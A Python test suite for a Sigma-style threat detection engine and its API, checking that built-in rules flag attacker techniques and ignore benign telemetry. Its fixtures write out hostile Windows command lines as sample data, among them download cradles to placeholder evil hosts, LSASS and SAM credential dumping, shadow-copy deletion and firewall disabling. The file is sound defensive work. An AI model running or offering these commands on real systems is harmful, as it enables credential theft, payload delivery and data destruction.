"""Isolated mock tests for Phase 4A Sigma-Lite Rule Engine and API endpoints."""

from __future__ import annotations

import base64
import json
from types import SimpleNamespace
from unittest.mock import patch

from fastapi.testclient import TestClient
import pytest

from backend.main import app
from backend.modules import sigma_lite
from backend.modules.sigma_lite import (
    MAX_CUSTOM_RULES_BYTES,
    evaluate_sigma_rules,
    list_builtin_rules,
    parse_custom_rules,
)

client = TestClient(app)


# ---------------------------------------------------------------------------
# 1. True Positive Tests (Built-in High-Signal DFIR Rules)
# ---------------------------------------------------------------------------


def test_builtin_true_positives_core_ttps() -> None:
    scan_context = {
        "processes": [
            {
                "name": "powershell.exe",
                "exe": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "cmdline": "powershell.exe -NoP -W Hidden -Enc JABjAGwAaQBlAG4AdAA9AE4AZQB3AC0ATwBiAGoAZQBjAHQA",
            },
            {
                "name": "vssadmin.exe",
                "exe": r"C:\Windows\System32\vssadmin.exe",
                "cmdline": "vssadmin.exe delete shadows /all /quiet",
            },
            {
                "name": "powershell.exe",
                "exe": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "parent_exe": r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
                "cmdline": "powershell.exe -Command Invoke-WebRequest http://evil.example/a.ps1 | iex",
            },
            {
                "name": "rundll32.exe",
                "exe": r"C:\Windows\System32\rundll32.exe",
                "cmdline": r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 648 C:\Users\analyst\AppData\Local\Temp\lsass.dmp full",
            },
            {
                "name": "reg.exe",
                "exe": r"C:\Windows\System32\reg.exe",
                "cmdline": r"reg save HKLM\SAM C:\Users\analyst\AppData\Local\Temp\sam.hiv",
            },
        ],
        "events": [
            {
                "event_id": 1102,
                "channel": "Security",
                "details": "The audit log was cleared.",
                "timestamp": "2026-12-02T10:00:00Z",
            },
            {
                "event_id": 5001,
                "channel": "Microsoft-Windows-Windows Defender/Operational",
                "details": "Microsoft Defender Antivirus Real-time Protection was disabled.",
            },
            {
                "event_id": 7045,
                "channel": "System",
                "service_name": "EvilSvc",
                "image_path": r"cmd.exe /c powershell -nop -c calc.exe",
                "details": r"A service was installed in the system: C:\Users\analyst\AppData\Local\Temp\drop.exe",
            },
        ],
        "network": {
            "records": [
                {
                    "process_name": "powershell.exe",
                    "remote_ip": "185.220.101.45",
                    "remote_port": 443,
                    "status": "ESTABLISHED",
                }
            ]
        },
        "rmmRemnants": {
            "findings": [
                {
                    "tool_name": "AnyDesk",
                    "category": "rmm",
                    "status": "remnant_uninstalled",
                    "evidence_summary": "Uninstalled remnant (binary missing/unregistered; leftovers persist)",
                },
                {
                    "tool_name": "ngrok",
                    "category": "tunnel",
                    "status": "active_installed",
                    "evidence_summary": "Installed / active binary detected",
                },
            ]
        },
    }

    res = evaluate_sigma_rules(
        scan_context=scan_context,
        include_builtin=True,
        include_live=False,
    )

    assert res["status"] == "ok"
    assert res["rule_errors"] == []
    assert res["summary"]["builtin_rules_count"] >= 20
    assert res["summary"]["records_evaluated"] == 11

    matched_ids = {d["rule_id"] for d in res["detections"]}
    expected_ids = {
        "sigma-builtin-001",  # Encoded PowerShell
        "sigma-builtin-002",  # PowerShell Download Cradle
        "sigma-builtin-003",  # Shadow Copy Deletion
        "sigma-builtin-004",  # Event Log Clearing (1102)
        "sigma-builtin-005",  # LSASS comsvcs.dll MiniDump
        "sigma-builtin-006",  # Office -> PowerShell
        "sigma-builtin-011",  # Defender 5001
        "sigma-builtin-012",  # Suspicious 7045 service
        "sigma-builtin-016",  # LOLBin outbound public IP
        "sigma-builtin-018",  # Uninstalled RMM / Tunneling remnant
        "sigma-builtin-021",  # reg save HKLM\SAM
    }
    assert expected_ids.issubset(matched_ids)

    # Verify severity sorting: critical -> high -> medium -> low
    rank = {"critical": 0, "high": 1, "medium": 2, "low": 3}
    levels = [rank[d["level"]] for d in res["detections"]]
    assert levels == sorted(levels)


def test_builtin_true_positives_additional_ttps() -> None:
    scan_context = {
        "processes": [
            {
                "exe": r"C:\Windows\System32\certutil.exe",
                "cmdline": "certutil.exe -urlcache -split -f http://evil.test/p.bin p.bin",
            },
            {
                "exe": r"C:\Windows\System32\mshta.exe",
                "cmdline": "mshta.exe https://evil.test/payload.hta",
            },
            {
                "exe": r"C:\Windows\System32\bitsadmin.exe",
                "cmdline": "bitsadmin /transfer job1 http://evil.test/a.exe C:\\Temp\\a.exe",
            },
            {
                "exe": r"C:\Windows\System32\regsvr32.exe",
                "cmdline": "regsvr32 /s /n /u /i:http://evil.test/file.sct scrobj.dll",
            },
            {
                "exe": r"C:\Windows\System32\netsh.exe",
                "cmdline": "netsh advfirewall set allprofiles state off",
            },
            {
                "exe": r"C:\Windows\System32\nltest.exe",
                "cmdline": "nltest /domain_trusts /all_trusts",
            },
            {
                "exe": r"C:\Windows\System32\wbem\WMIC.exe",
                "cmdline": "wmic process call create powershell.exe",
            },
        ],
        "persistence": [
            {
                "name": "Updater",
                "path": r"C:\Users\alice\AppData\Local\Temp\updater.exe",
                "registry_key": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
            }
        ],
        "artifacts": [
            {
                "source": "RunMRU",
                "command": "mshta https://clickfix.example/verify.hta",
            }
        ],
        "events": [
            {
                "event_id": 4720,
                "channel": "Security",
                "details": "A user account was created: backdoor_admin",
            }
        ],
    }

    res = evaluate_sigma_rules(scan_context=scan_context, include_builtin=True, include_live=False)
    matched_ids = {d["rule_id"] for d in res["detections"]}
    for rid in (
        "sigma-builtin-007",  # Certutil
        "sigma-builtin-008",  # MSHTA
        "sigma-builtin-009",  # Bitsadmin
        "sigma-builtin-010",  # Regsvr32
        "sigma-builtin-013",  # Suspicious persistence in Temp
        "sigma-builtin-014",  # Account creation 4720
        "sigma-builtin-015",  # WMI process call create
        "sigma-builtin-017",  # ClickFix / RunMRU
        "sigma-builtin-019",  # Active recon nltest
        "sigma-builtin-020",  # Firewall tampering
    ):
        assert rid in matched_ids


# ---------------------------------------------------------------------------
# 2. False Positive (Negative) Tests — CRITICAL
# ---------------------------------------------------------------------------


def test_false_positives_benign_telemetry_zero_alerts() -> None:
    benign_context = {
        "processes": [
            # Benign PowerShell with -ErrorAction (must NOT match -e / -enc)
            {
                "name": "powershell.exe",
                "exe": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "cmdline": r"powershell.exe -NoProfile -ErrorAction SilentlyContinue -File C:\Scripts\health.ps1",
            },
            # Bare shells without malicious arguments
            {
                "name": "powershell.exe",
                "exe": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "cmdline": "powershell.exe",
            },
            {
                "name": "cmd.exe",
                "exe": r"C:\Windows\System32\cmd.exe",
                "cmdline": "cmd.exe /c echo hello",
            },
            # Benign certutil hashfile
            {
                "name": "certutil.exe",
                "exe": r"C:\Windows\System32\certutil.exe",
                "cmdline": "certutil -hashfile test.exe SHA256",
            },
        ],
        "events": [
            # Normal 7045 vendor service installation
            {
                "event_id": 7045,
                "channel": "System",
                "service_name": "VendorUpdateSvc",
                "image_path": r"C:\Program Files\Vendor\svc.exe",
                "details": r"Service VendorUpdateSvc installed with binary C:\Program Files\Vendor\svc.exe",
            }
        ],
        "network": {
            "records": [
                # LOLBin connecting to loopback / RFC1918 private IPs only
                {
                    "process_name": "powershell.exe",
                    "remote_ip": "127.0.0.1",
                    "remote_port": 5985,
                    "status": "ESTABLISHED",
                },
                {
                    "process_name": "powershell.exe",
                    "remote_ip": "192.168.1.10",
                    "remote_port": 443,
                    "status": "ESTABLISHED",
                },
                {
                    "process_name": "cmd.exe",
                    "remote_ip": "10.0.0.25",
                    "remote_port": 8080,
                    "status": "ESTABLISHED",
                },
            ]
        },
        "persistence": [
            {
                "name": "SecurityHealth",
                "path": r"C:\Windows\System32\SecurityHealthSystray.exe",
                "registry_key": r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run",
            }
        ],
        "rmmRemnants": {
            "findings": [
                {
                    "tool_name": "TeamViewer",
                    "category": "rmm",
                    "status": "active_installed",
                    "evidence_summary": "Installed / active binary or service detected",
                }
            ]
        },
    }

    res = evaluate_sigma_rules(
        scan_context=benign_context,
        include_builtin=True,
        include_live=False,
    )

    assert res["status"] == "ok"
    assert res["detections"] == [], f"Unexpected false positives: {res['detections']}"
    assert res["summary"]["total_detections"] == 0


# ---------------------------------------------------------------------------
# 3. Custom Rule Parsing & Evaluation Tests (YAML + JSON + Malformed)
# ---------------------------------------------------------------------------


def test_custom_multidoc_yaml_rules_modifiers_and_filter() -> None:
    yaml_rules = """
# Custom Sigma Rule 1: uses |contains, |all, and not filter
title: Custom Suspicious Curl Pipe
id: custom-yaml-001
level: high
tags:
  - attack.execution
  - attack.t1059
logsource:
  category: process_creation
detection:
  selection:
    Image|endswith: 'curl.exe'
    CommandLine|contains|all:
      - 'http'
      - '--insecure'
  filter_internal:
    CommandLine|contains: 'intranet.corp.local'
  condition: selection and not filter_internal
falsepositives:
  - Internal curl health checks
---
# Custom Sigma Rule 2: uses |startswith
title: Custom Staging Prefix Match
id: custom-yaml-002
level: medium
logsource:
  category: process_creation
detection:
  selection:
    Image|startswith: 'C:\\Staging\\'
  condition: selection
"""

    scan_context = {
        "processes": [
            {
                "exe": r"C:\Windows\System32\curl.exe",
                "cmdline": "curl.exe --insecure https://malicious.example/stage.sh",
            },
            {
                "exe": r"C:\Windows\System32\curl.exe",
                "cmdline": "curl.exe --insecure https://intranet.corp.local/health",
            },
            {
                "exe": r"C:\Staging\beacon.exe",
                "cmdline": r"C:\Staging\beacon.exe --run",
            },
        ]
    }

    res = evaluate_sigma_rules(
        scan_context=scan_context,
        custom_rules_text=yaml_rules,
        include_builtin=False,
        include_live=False,
    )

    assert res["rule_errors"] == []
    assert res["summary"]["custom_rules_count"] == 2
    assert res["summary"]["builtin_rules_count"] == 0
    assert res["summary"]["total_detections"] == 2

    by_id = {d["rule_id"]: d for d in res["detections"]}
    assert "custom-yaml-001" in by_id
    assert "custom-yaml-002" in by_id
    assert by_id["custom-yaml-001"]["mitre_techniques"] == ["T1059"]
    assert by_id["custom-yaml-001"]["builtin"] is False
    # Filtered internal curl must NOT be present
    assert "intranet.corp.local" not in by_id["custom-yaml-001"]["evidence"]


def test_custom_json_rules_and_malformed_error_isolation() -> None:
    json_payload = json.dumps(
        {
            "rules": [
                {
                    "id": "custom-json-001",
                    "title": "Custom JSON Valid Rule",
                    "level": "critical",
                    "mitre_techniques": ["T1059.003"],
                    "logsource": {"category": "process_creation"},
                    "detection": {
                        "selection": {"CommandLine|contains": "evil_marker_999"},
                        "condition": "selection",
                    },
                },
                {
                    "id": "custom-json-broken-1",
                    "title": "Missing Condition Rule",
                    "detection": {"selection": {"CommandLine|contains": "abc"}},
                },
                {
                    "id": "custom-json-broken-2",
                    "title": "Bad Regex Rule",
                    "detection": {
                        "selection": {"CommandLine|re": "[unclosed(regex"},
                        "condition": "selection",
                    },
                },
                {
                    "id": "custom-json-broken-3",
                    "title": "Overlong Regex Rule",
                    "detection": {
                        "selection": {"CommandLine|re": "a" * 300},
                        "condition": "selection",
                    },
                },
            ]
        }
    )

    res = evaluate_sigma_rules(
        scan_context={"processes": [{"exe": "cmd.exe", "cmdline": "cmd /c evil_marker_999"}]},
        custom_rules_text=json_payload,
        include_builtin=False,
        include_live=False,
    )

    assert res["status"] == "ok"
    assert res["summary"]["custom_rules_count"] == 1
    assert res["summary"]["total_detections"] == 1
    assert res["detections"][0]["rule_id"] == "custom-json-001"
    assert len(res["rule_errors"]) == 3


# ---------------------------------------------------------------------------
# 4. Security, Path Masking, Deduplication & Live Fallback Tests
# ---------------------------------------------------------------------------


def test_user_path_masking_and_deduplication() -> None:
    dup_proc = {
        "exe": r"C:\Windows\System32\rundll32.exe",
        "cmdline": r"rundll32.exe C:\Users\analyst\AppData\Local\Temp\drop.exe,Run",
    }
    res = evaluate_sigma_rules(
        scan_context={"processes": [dup_proc, dict(dup_proc)]},
        include_builtin=True,
        include_live=False,
    )

    hits = [d for d in res["detections"] if d["rule_id"] == "sigma-builtin-010"]
    # Deduplicated to 1 hit despite 2 identical input records
    assert len(hits) == 1
    hit = hits[0]
    assert "analyst" not in hit["evidence"].lower()
    assert r"C:\Users\<REDACTED>\AppData\Local\Temp\drop.exe" in hit["evidence"]
    for val in hit["matched_fields"].values():
        assert "analyst" not in val.lower()


def test_custom_rules_size_limit_rejected() -> None:
    oversized = "a" * (MAX_CUSTOM_RULES_BYTES + 10)
    with pytest.raises(ValueError, match="1 MB"):
        parse_custom_rules(oversized)


def test_live_fallback_uses_psutil_safely_only_when_enabled() -> None:
    fake_proc = SimpleNamespace(
        info={
            "pid": 4242,
            "ppid": 100,
            "name": "vssadmin.exe",
            "exe": r"C:\Windows\System32\vssadmin.exe",
            "cmdline": ["vssadmin.exe", "delete", "shadows", "/all"],
            "username": "DOMAIN\\user",
        }
    )

    with patch.object(sigma_lite.psutil, "process_iter", return_value=iter([fake_proc])) as mock_iter:
        res_live = evaluate_sigma_rules(scan_context=None, include_builtin=True, include_live=True)
        assert mock_iter.called
        assert "live:processes" in res_live["summary"]["sources_evaluated"]
        assert any(d["rule_id"] == "sigma-builtin-003" for d in res_live["detections"])

    with patch.object(sigma_lite.psutil, "process_iter") as mock_iter_off:
        res_off = evaluate_sigma_rules(scan_context=None, include_builtin=True, include_live=False)
        assert not mock_iter_off.called
        assert res_off["summary"]["records_evaluated"] == 0
        assert res_off["detections"] == []


# ---------------------------------------------------------------------------
# 5. FastAPI TestClient Endpoint Tests
# ---------------------------------------------------------------------------


def test_api_get_sigma_rules() -> None:
    resp = client.get("/api/v1/sigma/rules")
    assert resp.status_code == 200
    body = resp.json()
    assert body["status"] == "ok"
    assert body["total_rules"] >= 20
    assert len(body["rules"]) == body["total_rules"]
    sample = body["rules"][0]
    for field in ("id", "title", "level", "category", "mitre_techniques", "description"):
        assert field in sample


def test_api_post_sigma_evaluate_and_size_guard() -> None:
    resp = client.post(
        "/api/v1/sigma/evaluate",
        json={
            "scan_context": {
                "processes": [
                    {
                        "exe": r"C:\Windows\System32\vssadmin.exe",
                        "cmdline": "vssadmin delete shadows /all /quiet",
                    }
                ]
            },
            "include_builtin": True,
            "include_live": False,
        },
    )
    assert resp.status_code == 200
    data = resp.json()
    assert data["status"] == "ok"
    assert data["summary"]["total_detections"] >= 1
    assert any(d["rule_id"] == "sigma-builtin-003" for d in data["detections"])

    # > 1 MB custom rules must return HTTP 400
    resp_big = client.post(
        "/api/v1/sigma/evaluate",
        json={
            "custom_rules_text": "x" * (MAX_CUSTOM_RULES_BYTES + 1),
            "include_builtin": False,
            "include_live": False,
        },
    )
    assert resp_big.status_code == 400


# ---------------------------------------------------------------------------
# 6. Phase 4A.1 Enhancements: Base64 Decoding, Attack Chain & Coverage Tests
# ---------------------------------------------------------------------------


def test_base64_utf16le_decode_and_path_masking() -> None:
    raw_cmd = r"whoami; C:\Users\analyst\AppData\drop.exe"
    b64_utf16 = base64.b64encode(raw_cmd.encode("utf-16-le")).decode("ascii")

    res = evaluate_sigma_rules(
        scan_context={
            "processes": [
                {
                    "exe": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                    "cmdline": f"powershell.exe -NoP -W Hidden -enc {b64_utf16}",
                }
            ]
        },
        include_builtin=True,
        include_live=False,
    )

    hits = [d for d in res["detections"] if d["rule_id"] == "sigma-builtin-001"]
    assert len(hits) == 1
    decoded = hits[0]["decoded_payload"]
    assert decoded is not None
    assert "whoami" in decoded
    assert "analyst" not in decoded.lower()
    assert r"C:\Users\<REDACTED>\AppData\drop.exe" in decoded


def test_base64_utf8_decode_and_noise_rejection() -> None:
    # 1) Valid UTF-8 Base64 inside FromBase64String (missing padding tested too)
    utf8_payload = "curl http://evil.example/stage.ps1 | iex"
    b64_utf8_unpadded = base64.b64encode(utf8_payload.encode("utf-8")).decode("ascii").rstrip("=")

    res_utf8 = evaluate_sigma_rules(
        scan_context={
            "processes": [
                {
                    "exe": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                    "cmdline": (
                        "powershell.exe -W Hidden -EP Bypass -Command "
                        f"[System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String('{b64_utf8_unpadded}'))"
                    ),
                }
            ]
        },
        include_builtin=True,
        include_live=False,
    )
    hits_utf8 = [d for d in res_utf8["detections"] if d["rule_id"] == "sigma-builtin-001"]
    assert len(hits_utf8) == 1
    assert hits_utf8[0]["decoded_payload"] == utf8_payload

    # 2) SHA-256 hex hash and random binary / corrupted base64 must return decoded_payload=None
    sha256_hash = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
    random_binary_b64 = base64.b64encode(bytes(range(0, 32))).decode("ascii")

    res_noise = evaluate_sigma_rules(
        scan_context={
            "processes": [
                {
                    "exe": r"C:\Windows\System32\vssadmin.exe",
                    "cmdline": f"vssadmin delete shadows /all /quiet # {sha256_hash}",
                },
                {
                    "exe": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                    "cmdline": f"powershell.exe -enc {random_binary_b64}",
                },
            ]
        },
        include_builtin=True,
        include_live=False,
    )
    by_id = {d["rule_id"]: d for d in res_noise["detections"]}
    assert "sigma-builtin-003" in by_id
    assert by_id["sigma-builtin-003"]["decoded_payload"] is None
    assert "sigma-builtin-001" in by_id
    assert by_id["sigma-builtin-001"]["decoded_payload"] is None


def test_attack_chain_single_vs_multi_stage_canonical_order() -> None:
    b64_ps = base64.b64encode("whoami".encode("utf-16-le")).decode("ascii")

    # Single tactic (Execution only) -> detected=False
    res_single = evaluate_sigma_rules(
        scan_context={
            "processes": [
                {
                    "exe": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                    "cmdline": f"powershell.exe -enc {b64_ps}",
                }
            ]
        },
        include_builtin=True,
        include_live=False,
    )
    chain_single = res_single["attack_chain"]
    assert chain_single["detected"] is False
    assert chain_single["stage_count"] == 1
    assert chain_single["chain_summary"] == "Execution"
    assert chain_single["stages"][0]["tactic"] == "Execution"
    assert "T1059.001" in chain_single["stages"][0]["techniques"]

    # Multi-stage (Impact input first, Execution input second -> canonical order Execution -> Impact)
    res_multi = evaluate_sigma_rules(
        scan_context={
            "processes": [
                {
                    "exe": r"C:\Windows\System32\vssadmin.exe",
                    "cmdline": "vssadmin delete shadows /all /quiet",
                },
                {
                    "exe": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                    "cmdline": f"powershell.exe -enc {b64_ps}",
                },
            ]
        },
        include_builtin=True,
        include_live=False,
    )
    chain_multi = res_multi["attack_chain"]
    assert chain_multi["detected"] is True
    assert chain_multi["stage_count"] >= 2
    assert chain_multi["chain_summary"] == "Execution -> Impact"
    assert [s["tactic"] for s in chain_multi["stages"]] == ["Execution", "Impact"]
    assert chain_multi["stages"][1]["max_level"] == "critical"


def test_coverage_gap_analysis_processes_only() -> None:
    res = evaluate_sigma_rules(
        scan_context={
            "processes": [
                {
                    "exe": r"C:\Windows\System32\cmd.exe",
                    "cmdline": "cmd.exe /c echo ok",
                }
            ]
        },
        include_builtin=True,
        include_live=False,
    )
    cov = res["coverage"]
    assert "process_creation" in cov["covered_categories"]
    assert "event_log" in cov["missing_categories"]
    assert "network_connection" in cov["missing_categories"]
    assert cov["rules_blind_count"] > 0
    assert cov["rules_with_telemetry"] + cov["rules_blind_count"] == res["summary"]["rules_loaded"]
    gap_cats = [g["category"] for g in cov["gaps"]]
    assert "event_log" in gap_cats
    assert "network_connection" in gap_cats
    # Verify gaps are sorted descending by unaudited_rules
    unaudited_counts = [g["unaudited_rules"] for g in cov["gaps"]]
    assert unaudited_counts == sorted(unaudited_counts, reverse=True)


def test_api_sigma_evaluate_includes_attack_chain_coverage_and_decoded_payload() -> None:
    b64_ps = base64.b64encode("ipconfig /all".encode("utf-16-le")).decode("ascii")
    resp = client.post(
        "/api/v1/sigma/evaluate",
        json={
            "scan_context": {
                "processes": [
                    {
                        "exe": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                        "cmdline": f"powershell.exe -enc {b64_ps}",
                    },
                    {
                        "exe": r"C:\Windows\System32\vssadmin.exe",
                        "cmdline": "vssadmin delete shadows /all /quiet",
                    },
                ]
            },
            "include_builtin": True,
            "include_live": False,
        },
    )
    assert resp.status_code == 200
    data = resp.json()

    assert "attack_chain" in data
    assert data["attack_chain"]["detected"] is True
    assert data["attack_chain"]["chain_summary"] == "Execution -> Impact"

    assert "coverage" in data
    assert "process_creation" in data["coverage"]["covered_categories"]
    assert "event_log" in data["coverage"]["missing_categories"]
    assert data["coverage"]["rules_blind_count"] > 0

    by_id = {d["rule_id"]: d for d in data["detections"]}
    assert by_id["sigma-builtin-001"]["decoded_payload"] == "ipconfig /all"
    assert by_id["sigma-builtin-003"]["decoded_payload"] is None
